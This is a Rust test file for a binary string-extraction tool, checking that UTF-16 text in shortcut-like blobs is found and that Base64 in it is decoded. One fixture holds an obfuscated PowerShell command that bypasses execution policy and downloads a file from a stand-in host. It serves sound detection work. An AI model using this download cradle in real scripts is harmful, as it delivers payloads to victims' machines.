//! UTF-16 text in binaries without a format pass, such as Windows shortcuts.

use stng::{ExtractOptions, StringMethod, extract_strings_with_options};

fn utf16le(s: &str) -> Vec<u8> {
    s.encode_utf16().flat_map(u16::to_le_bytes).collect()
}

/// A shortcut-shaped blob: a binary header, then a UTF-16 PowerShell argument
/// whose command is Base64. The decoded command must surface.
#[test]
fn shortcut_utf16_arguments_are_extracted_and_decoded() {
    let mut data = vec![0x4c, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0];
    data.resize(76, 0);
    // `$a='C:\Users\Public\x.ps1';(New-Object Net.WebClient).DownloadFile('https://example.com/x',$a)`
    let args = "-ep bypass -c \"iex([Text.Encoding]::ASCII.GetString([Convert]::FromBase64String('JGE9J0M6XFVzZXJzXFB1YmxpY1x4LnBzMSc7KE5ldy1PYmplY3QgTmV0LldlYkNsaWVudCkuRG93bmxvYWRGaWxlKCdodHRwczovL2V4YW1wbGUuY29tL3gnLCRhKQ==')))\"";
    data.extend(utf16le(args));
    data.extend([0, 0, 0, 0]);

    let strings = extract_strings_with_options(&data, &ExtractOptions::default());
    assert!(
        strings
            .iter()
            .any(|s| s.method == StringMethod::WideString && s.value.contains("FromBase64String")),
        "UTF-16 argument not extracted: {strings:#?}"
    );
    assert!(
        strings
            .iter()
            .any(|s| s.method == StringMethod::Base64Decode && s.value.contains("DownloadFile")),
        "Base64 command not decoded: {strings:#?}"
    );
}

/// Text holds no UTF-16 runs; the wide scan must not invent any.
#[test]
fn text_yields_no_wide_strings() {
    let strings = extract_strings_with_options(
        b"plain text with enough words to be a string\n",
        &ExtractOptions::default(),
    );
    assert!(strings.iter().all(|s| s.method != StringMethod::WideString));
}
